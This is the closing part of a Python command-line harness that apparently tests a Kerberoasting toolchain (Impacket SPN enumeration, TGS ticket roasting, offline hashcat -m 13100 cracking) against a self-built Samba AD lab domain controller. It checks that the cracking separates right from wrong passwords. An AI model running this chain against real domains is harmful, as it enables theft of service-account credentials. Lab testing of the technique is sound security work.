            lines.append("OK   the line's owner (%s) opens the ticket"
                         % info["owner"])
        else:
            ok = False
            lines.append("FAIL the line's owner does NOT open the "
                         "ticket: %s" % why)

        # The line's REALM must be the realm the ticket itself
        # carries.  hashcat's mode 13100 does not use the realm field
        # either, so nothing else on this path would ever notice a
        # line that names the wrong domain.
        rok, rwhy = verify_ticket_realm(line, LAB_USER_PASSWORD)
        if rok:
            lines.append("OK   the line's realm is the realm the ticket "
                         "itself carries")
        else:
            ok = False
            lines.append("FAIL the line's realm is NOT the realm the "
                         "ticket carries: %s" % rwhy)

        line_path = os.path.join(tmp, "line.txt")
        with open(line_path, "w") as fh:
            fh.write(line + "\n")
        cracked, out = hashcat_crack(line_path, LAB_USER_PASSWORD)
        if not cracked:
            ok = False
            lines.append("FAIL hashcat did NOT crack the roasted ticket")
        else:
            lines.append("OK   hashcat -m %s CRACKED the ticket offline"
                         % HASHCAT_MODE)
        # The crack must DISCRIMINATE: a wrong password must not crack.
        cracked2, out2 = hashcat_crack(line_path, "NotThePassword!")
        if cracked2:
            ok = False
            lines.append("FAIL a WRONG password also cracked the ticket")
        else:
            lines.append("OK   a wrong password does NOT crack the ticket")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)

    print("\n".join(lines))
    print("doctor: %s" % ("PASS" if ok else "FAIL"))
    return 0 if ok else 1


def cmd_blocker(args):
    """The recorded blocker, checked: can a Docker secret even work here?"""
    lines = []
    rc, out = _run(["docker", "secret", "create", "hex-impacket-probe",
                    "/dev/null"], timeout=120)
    lines.append("`docker secret create` exited %d" % rc)
    tail = out.strip().splitlines()[-3:] if out.strip() else []
    for t in tail:
        lines.append("    %s" % t)
    if rc != 0:
        lines.append("OK   a Docker secret cannot be created on this node, "
                     "so a secret was NEVER the missing piece")
    else:
        lines.append("NOTE this node CAN create a Docker secret, so the "
                     "recorded blocker needs a different explanation")
    print("\n".join(lines))
    return 0


def build_parser():
    p = argparse.ArgumentParser(
        prog="g4_impacket_ad_toolchain.py",
        description="The Impacket/AD toolchain, measured against a "
                    "self-built Samba AD DC.")
    sub = p.add_subparsers(dest="cmd")

    s = sub.add_parser("selftest", help="the offline checks")
    s.set_defaults(fn=cmd_selftest)

    s = sub.add_parser("lab-up", help="provision and start the DC")
    s.set_defaults(fn=cmd_lab_up)

    s = sub.add_parser("lab-down", help="stop the DC")
    s.set_defaults(fn=cmd_lab_down)

    s = sub.add_parser("enumerate", help="impacket's SPN enumeration")
    s.add_argument("--dc-ip")
    s.set_defaults(fn=cmd_enumerate)

    s = sub.add_parser("roast", help="the corrected TGS-REQ and the line")
    s.add_argument("--dc-ip")
    s.add_argument("--spn", default=LAB_SPN)
    s.add_argument("--owner", default=LAB_USER)
    s.add_argument("--out")
    s.set_defaults(fn=cmd_roast)

    s = sub.add_parser("crack", help="hashcat -m 13100 against a line")
    s.add_argument("line")
    s.add_argument("--password", required=True)
    s.set_defaults(fn=cmd_crack)

    s = sub.add_parser("verify", help="check a line against a password, "
                                       "on the ticket itself")
    s.add_argument("line")
    s.add_argument("--password", required=True)
    s.set_defaults(fn=cmd_verify)

    s = sub.add_parser("doctor", help="the whole chain, end to end")
    s.add_argument("--dc-ip")
    s.set_defaults(fn=cmd_doctor)

    s = sub.add_parser("blocker", help="can a Docker secret work here?")
    s.set_defaults(fn=cmd_blocker)

    return p


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    parser = build_parser()
    args = parser.parse_args(argv)
    if not getattr(args, "fn", None):
        parser.print_help()
        return 2
    try:
        return args.fn(args)
    except ToolError as ex:
        print("%s" % ex, file=sys.stderr)
        return 1
    except KeyboardInterrupt:
        return 130


if __name__ == "__main__":
    sys.exit(main())
